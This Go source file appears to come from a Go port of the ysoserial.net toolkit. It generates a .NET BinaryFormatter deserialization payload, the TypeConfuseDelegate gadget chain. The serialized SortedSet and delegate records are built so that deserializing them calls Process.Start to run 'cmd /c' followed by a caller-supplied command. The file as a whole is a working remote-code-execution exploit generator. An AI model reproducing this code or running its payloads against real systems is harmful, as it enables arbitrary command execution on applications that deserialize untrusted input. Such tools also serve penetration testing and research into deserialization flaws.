package gadgetchains

import (
	"fmt"
	"github.com/esonhugh/ysoysoserial.net/dotnet/assemblies"
	"github.com/esonhugh/ysoysoserial.net/dotnet/enums"
	"github.com/esonhugh/ysoysoserial.net/dotnet/types"
)

type TypeConfuseDelegate struct {
	*types.SerializedStream
}

func (g *TypeConfuseDelegate) GetStream() *types.SerializedStream {
	return g.SerializedStream
}

func (g *TypeConfuseDelegate) Generate(cmd string) (ISerializedStream, error) {
	mscorlib := assemblies.Versions["4.0.0.0"]["mscorlib"]
	system := assemblies.Versions["4.0.0.0"]["System"]

	stream := types.NewSerializedStream()

	library := &types.BinaryLibrary{
		LibraryId:   2,
		LibraryName: system.String(),
	}

	objId8 := &types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       8,
			Name:        "System.DelegateSerializationHolder+DelegateEntry",
			MemberNames: []string{"type", "assembly", "target", "targetTypeAssembly", "targetTypeName", "methodName", "delegateEntry"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.BinaryType_String, enums.BinaryType_String, enums.Object, enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.SystemClass},
			AdditionalInfos: []interface{}{"System.DelegateSerializationHolder+DelegateEntry"},
		},
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 11, String: fmt.Sprintf("System.Func`3[[%s],[%s],[%s]]", mscorlib.QualifiedName("System.String"), mscorlib.QualifiedName("System.String"), system.QualifiedName("System.Diagnostics.Process"))},
			&types.BinaryObjectString{ObjId: 12, String: mscorlib.String()},
			&types.ObjectNull{},
			&types.BinaryObjectString{ObjId: 13, String: system.String()},
			&types.BinaryObjectString{ObjId: 14, String: "System.Diagnostics.Process"},
			&types.BinaryObjectString{ObjId: 15, String: "Start"},
			&types.MemberReference{IdRef: 16},
		},
	}

	objId9 := &types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       9,
			Name:        "System.Reflection.MemberInfoSerializationHolder",
			MemberNames: []string{"Name", "AssemblyName", "ClassName", "Signature", "Signature2", "MemberType", "GenericArguments"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.BinaryType_String, enums.Primitive, enums.SystemClass},
			AdditionalInfos: []interface{}{enums.Int32, "System.Type[]"},
		},
		MemberValues: []interface{}{
			&types.MemberReference{IdRef: 15},
			&types.MemberReference{IdRef: 13},
			&types.MemberReference{IdRef: 14},
			&types.BinaryObjectString{ObjId: 20, String: "System.Diagnostics.Process Start(System.String, System.String)"},
			&types.BinaryObjectString{ObjId: 21, String: "System.Diagnostics.Process Start(System.String, System.String)"},
			int32(8),
			&types.ObjectNull{},
		},
	}

	stream.AddRecord(&types.SerializationHeaderRecord{RootId: 1, HeaderId: -1, MajorVersion: 1, MinorVersion: 0})
	stream.AddRecord(library)
	stream.AddRecord(&types.ClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       1,
			Name:        fmt.Sprintf("System.Collections.Generic.SortedSet`1[[%s]]", mscorlib.QualifiedName("System.String")),
			MemberNames: []string{"Count", "Comparer", "Version", "Items"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.Primitive, enums.SystemClass, enums.Primitive, enums.StringArray},
			AdditionalInfos: []interface{}{
				enums.Int32,
				fmt.Sprintf("System.Collections.Generic.ComparisonComparer`1[[%s]]", mscorlib.QualifiedName("System.String")),
				enums.Int32,
			},
		},
		LibraryId: library.LibraryId,
		MemberValues: []interface{}{
			int32(2),
			&types.MemberReference{IdRef: 3},
			int32(2),
			&types.MemberReference{IdRef: 4},
		},
	})
	stream.AddRecord(&types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       3,
			Name:        fmt.Sprintf("System.Collections.Generic.ComparisonComparer`1[[%s]]", mscorlib.QualifiedName("System.String")),
			MemberNames: []string{"_comparison"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.SystemClass},
			AdditionalInfos: []interface{}{"System.DelegateSerializationHolder"},
		},
		MemberValues: []interface{}{
			&types.MemberReference{IdRef: 5},
		},
	})
	stream.AddRecord(&types.ArraySingleString{
		ArrayInfo: &types.ArrayInfo{ObjId: 4, MemberCount: 2},
		Members: []types.Record{
			&types.BinaryObjectString{ObjId: 6, String: "/c " + cmd},
			&types.BinaryObjectString{ObjId: 7, String: "cmd"},
		},
	})
	stream.AddRecord(&types.SystemClassWithMembersAndTypes{
		ClassInfo: &types.ClassInfo{
			ObjId:       5,
			Name:        "System.DelegateSerializationHolder",
			MemberNames: []string{"Delegate", "method0", "method1"},
		},
		MemberTypeInfo: &types.MemberTypeInfo{
			BinaryTypeEnums: []enums.BinaryTypeEnum{enums.SystemClass, enums.SystemClass, enums.SystemClass},
			AdditionalInfos: []interface{}{
				"System.DelegateSerializationHolder+DelegateEntry",
				"System.Reflection.MemberInfoSerializationHolder",
				"System.Reflection.MemberInfoSerializationHolder",
			},
		},
		MemberValues: []interface{}{
			&types.MemberReference{IdRef: 8},
			&types.MemberReference{IdRef: 9},
			&types.MemberReference{IdRef: 10},
		},
	})
	stream.AddRecord(objId8)
	stream.AddRecord(objId9)
	stream.AddRecord(&types.ClassWithId{
		ObjId:      10,
		MetadataId: 9,
		Stream:     stream,
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 22, String: "Compare"},
			&types.MemberReference{IdRef: 12},
			&types.BinaryObjectString{ObjId: 24, String: "System.String"},
			&types.BinaryObjectString{ObjId: 25, String: "Int32 Compare(System.String, System.String)"},
			&types.BinaryObjectString{ObjId: 26, String: "System.Int32 Compare(System.String, System.String)"},
			int32(8),
			&types.ObjectNull{},
		},
	})
	stream.AddRecord(&types.ClassWithId{
		ObjId:      16,
		MetadataId: 8,
		Stream:     stream,
		MemberValues: []interface{}{
			&types.BinaryObjectString{ObjId: 27, String: fmt.Sprintf("System.Comparison`1[[%s]]", mscorlib.QualifiedName("System.String"))},
			&types.MemberReference{IdRef: 12},
			&types.ObjectNull{},
			&types.MemberReference{IdRef: 12},
			&types.MemberReference{IdRef: 24},
			&types.MemberReference{IdRef: 22},
			&types.ObjectNull{},
		},
	})
	stream.AddRecord(&types.MessageEnd{})

	stream.SetObject(objId8.ClassInfo.ObjId, objId8)
	stream.SetObject(objId9.ClassInfo.ObjId, objId9)

	return &TypeConfuseDelegate{stream}, nil
}
